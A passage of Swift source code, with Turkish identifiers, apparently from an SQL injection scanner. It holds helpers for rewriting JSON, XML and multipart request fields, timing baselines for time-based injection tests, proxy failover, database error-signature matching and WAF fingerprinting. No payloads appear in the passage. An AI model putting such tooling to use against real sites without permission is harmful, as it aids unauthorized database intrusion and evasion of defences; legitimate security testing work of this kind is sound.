        guard let veri = govde.data(using: .utf8),
              var kok = try? JSONSerialization.jsonObject(with: veri) else { return govde }
        let yol = jsonYoluAyristir(anahtar)
        guard jsonYolundaDegerAta(&kok, yol: yol, yeniDeger: yeniDeger) else { return govde }
        guard JSONSerialization.isValidJSONObject(kok),
              let yeniVeri = try? JSONSerialization.data(withJSONObject: kok),
              let yeniMetin = String(data: yeniVeri, encoding: .utf8) else { return govde }
        return yeniMetin
    }

    private func xmlAlaniGuncelle(_ govde: String, etiket: String, yeniDeger: String) -> String {
        let desen = "<\(etiket)>[^<]*</\(etiket)>"
        guard let regex = try? NSRegularExpression(pattern: desen) else { return govde }
        let aralik = NSRange(govde.startIndex..., in: govde)
        return regex.stringByReplacingMatches(in: govde, range: aralik, withTemplate: "<\(etiket)>\(yeniDeger)</\(etiket)>")
    }

    private func multipartGovdeOlustur(alanlar: [String: String], sinir: String) -> Data {
        var govde = Data()
        for (ad, deger) in alanlar {
            govde.append("--\(sinir)\r\n".data(using: .utf8)!)
            govde.append("Content-Disposition: form-data; name=\"\(ad)\"\r\n\r\n".data(using: .utf8)!)
            govde.append("\(deger)\r\n".data(using: .utf8)!)
        }
        govde.append("--\(sinir)--\r\n".data(using: .utf8)!)
        return govde
    }

    // MARK: - Ağ yardımcıları

    private struct SQLiTemelOlcum {
        let govde: String
        let durumKodu: Int
        let sure: TimeInterval
    }

    /// Hem gövde (karşılaştırma için) hem de yanıt süresini (zaman tabanlı test için temel
    /// olarak) TEK istekte ölçer. Proxy ölürse dayanikliVeriGetir otomatik olarak başka proxy
    /// dener (bkz. yukarıdaki not); tüm proxy'ler tükenirse kutu.tukendiMi true olur ve nil döner.
    private func temelOlcumYap(_ istek: URLRequest?, kutu: SQLiOturumKutusu, yapilandirma: SQLiHedefYapilandirma) async -> SQLiTemelOlcum? {
        guard let istek else { return nil }
        let basla = Date()
        guard let (veri, http) = await dayanikliVeriGetir(istek, kutu: kutu, yapilandirma: yapilandirma) else { return nil }
        let sure = Date().timeIntervalSince(basla)
        let sinirliVeri = veri.count > azamiGovdeBayt ? veri.prefix(azamiGovdeBayt) : veri
        let govdeMetni = String(data: sinirliVeri, encoding: .utf8) ?? ""
        return SQLiTemelOlcum(govde: govdeMetni, durumKodu: http.statusCode, sure: sure)
    }

    private func istekGonderDetayli(_ istek: URLRequest?, kutu: SQLiOturumKutusu,
                                     yapilandirma: SQLiHedefYapilandirma) async -> (govde: String, durumKodu: Int, basliklar: [String: String])? {
        guard let istek else { return nil }
        guard let (veri, http) = await dayanikliVeriGetir(istek, kutu: kutu, yapilandirma: yapilandirma) else { return nil }
        let sinirliVeri = veri.count > azamiGovdeBayt ? veri.prefix(azamiGovdeBayt) : veri
        let govdeMetni = String(data: sinirliVeri, encoding: .utf8) ?? ""
        var basliklar: [String: String] = [:]
        for (anahtar, deger) in http.allHeaderFields {
            if let a = anahtar as? String, let d = deger as? String { basliklar[a] = d }
        }
        return (govdeMetni, http.statusCode, basliklar)
    }

    private func yanitSuresi(_ istek: URLRequest?, kutu: SQLiOturumKutusu, yapilandirma: SQLiHedefYapilandirma) async -> TimeInterval? {
        guard let istek else { return nil }
        let basla = Date()
        guard await dayanikliVeriGetir(istek, kutu: kutu, yapilandirma: yapilandirma) != nil else { return nil }
        return Date().timeIntervalSince(basla)
    }

    private func hataImzasiVarMi(_ govde: String) -> (imza: String, dbms: String)? {
        let kucuk = govde.lowercased()
        for (desen, dbms) in hataImzalari {
            if kucuk.contains(desen) { return (desen, dbms) }
        }
        return nil
    }

    private func wafImzasiVarMi(basliklar: [String: String], govde: String) -> String? {
        let kucukBasliklar = basliklar.reduce(into: [String: String]()) { $0[$1.key.lowercased()] = $1.value.lowercased() }
        if let sunucu = kucukBasliklar["server"] {
            if sunucu.contains("cloudflare") { return "Cloudflare" }
            if sunucu.contains("sucuri") { return "Sucuri" }
        }
        if kucukBasliklar["cf-ray"] != nil { return "Cloudflare" }
        if kucukBasliklar["x-sucuri-id"] != nil { return "Sucuri" }
        if kucukBasliklar["x-akamai-transformed"] != nil { return "Akamai" }
        let kucukGovde = govde.lowercased()
        if kucukGovde.contains("incapsula") { return "Imperva Incapsula" }
        if kucukGovde.contains("access denied") && kucukGovde.contains("mod_security") { return "ModSecurity" }
        return nil
    }
}
